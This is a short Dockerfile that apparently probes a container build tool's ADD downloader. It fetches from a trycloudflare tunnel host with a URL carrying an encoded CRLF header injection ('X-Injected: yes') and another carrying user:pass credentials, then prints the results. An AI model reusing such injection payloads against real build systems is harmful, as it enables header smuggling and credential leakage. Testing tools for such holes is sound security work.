FROM alpine:3.20
ADD http://adaptive-utah-insights-hansen.trycloudflare.com/crlftest%0d%0aX-Injected:%20yes%0d%0a%0d%0a /x1
ADD http://user:pass@adaptive-utah-insights-hansen.trycloudflare.com/userinfotest /x2
RUN echo ===ADDCRLF_BUILD===; cat /x1; echo; cat /x2
